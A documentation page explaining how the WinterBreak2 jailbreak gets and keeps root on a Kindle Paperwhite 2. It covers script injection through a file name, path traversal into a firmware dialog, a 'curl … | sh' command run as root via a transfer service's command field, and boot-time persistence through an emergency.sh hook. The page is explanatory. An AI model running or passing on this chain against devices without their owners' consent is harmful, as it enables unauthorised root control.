# What the jailbreak did

Part of the [kindle-waf-lab documentation](../README.md#documentation).

The jailbreak runs `sh` as root once and leaves that ability in place across reboots. This page shows how it did that on the Paperwhite 2 here, jailbroken with WinterBreak2: where the launchers get root, and what else that opens up. You can write apps without reading it. To install a jailbreak, follow [KindleModding's guide](https://kindlemodding.org/jailbreaking/), which picks the method for your model and firmware.

## Two jailbreaks with similar names

This Paperwhite 2 runs **WinterBreak2** (WB2) by Scam.Net and Penguins184, which enters through the Experimental Browser. The older **WinterBreak** by Hackerdude enters through the Store, via the Mesquito project, and needs the Kindle registered with Amazon ([KindleModding](https://kindlemodding.org/jailbreaking/WinterBreak/)). Per its [README](https://github.com/KindleModding/Winterbreak2), WB2 exists for the cases where that route fails. Everything below describes WB2.

## The chain, from the WB2 sources

1. The user presses the **Jailbreak** button on the wb2 page in the Experimental Browser.
2. The server returns a `.mobi` file whose name holds a `<script>` tag.
3. The download dialog prints the file name on the screen and runs that script.
4. The script asks pillow, the firmware service that draws the system dialogs, to open a dialog at the path `../../../../mnt/us/winterbreak2/dialoger`.
5. `dialoger.html` passes the command `curl -L https://kindlemodding.org/jb.sh | sh` to the service `com.lab126.transfer` through `nativeBridge`.
6. The service runs the command as root.

`jb.sh` is not signed, and TLS is the only check on who serves it. Whatever that address returns runs as root.

The pillow dialogs are HTML files in pillow's own directory, which is why a path with `../` leads out of it into the folder `winterbreak2/` in the root of the user disk. That is the folder the installation unpacks.

`nativeBridge` is a JavaScript object that pillow dialogs get and browser pages do not. It reads and sets LIPC properties. That is why the exploit opens its own HTML as a pillow dialog. `dialoger.html` uses it to send an upload request to `com.lab126.transfer`, the file-transfer service, which runs as root. The request's `source_command` field names a command whose output the service uploads, so the service runs that command as root, and WB2 puts `curl … | sh` there.

## What the payload does

This is a reading of `jb.sh` itself, the monolithic payload from kindlemodding.org:

1. Adds the community public key `pubdevkey01.pem` to the updater keystore (`/etc/uks`), so the updater starts accepting update packages signed with that key. The private key is public, in [KindleTool](https://github.com/KindleModding/KindleTool/blob/4fa6d0ca6c5ec24564e0f0f3a90dbe3618d6346a/KindleTool/create.c#L49), so anyone can build such a package.
2. Sets flags such as `MNTUS_EXEC` (execution from `/mnt/us`) and the developer and debug flags.
3. Lays out the jailbreak components: `kmc/` and `mkk/` with `su`, `sh_integration` together with its entries in `appreg.db`, the package manager KPM, FBInk, the developer key for Java kindlets, and the block on over-the-air updates described below.
4. Restarts the graphical shell, choosing the restart command from the files the firmware has.

The result is root, scriptlets, and the ability to run WAFs and native binaries. From here on your code, the community tools and anything else that gets onto the device can run as root. Running WB2 again on a jailbroken device changes nothing, because `jb.sh` sees the jailbreak and exits.

## Why root survives a reboot

`jb.sh` writes its files once to flash, which survives a reboot, so at the next boot everything is already in place:

- **The root filesystem.** The updater key, the flag files and the renamed `otaupd` and `otav3`. Without those two programs the firmware does not update and does not overwrite the root filesystem. To write there, `jb.sh` remounts `/` read-write, and protects its own files with `chattr +i`, so they can be deleted only after `chattr -i`.
- **`/var/local`.** The directories `kmc/` and `mkk/`, which hold `gandalf`, a BusyBox build owned by root with the setuid bit set. Through `/var/local/mkk/su`, sh_integration runs scriptlets as root. Here too are the entries in `appreg.db` that make `.sh` files show up as books.
- **The upstart job `/etc/upstart/kmc.conf`.** Upstart is the init system that starts the firmware services. At every boot this job checks whether `emergency.sh` is in the root of the disk and runs it if it is. This is the fallback for when scriptlets stop running, so any `emergency.sh` put on the disk runs as root at the next boot.

On the user disk the jailbreak leaves two folders. `libkh/` holds the jailbreak binaries that have to be reachable from `/mnt/us`, on the Paperwhite 2 only FBInk. The `kmc/` on the user disk holds the KPM data, for example the package database `kmc/kpm/kpm.db`. Leave both alone.
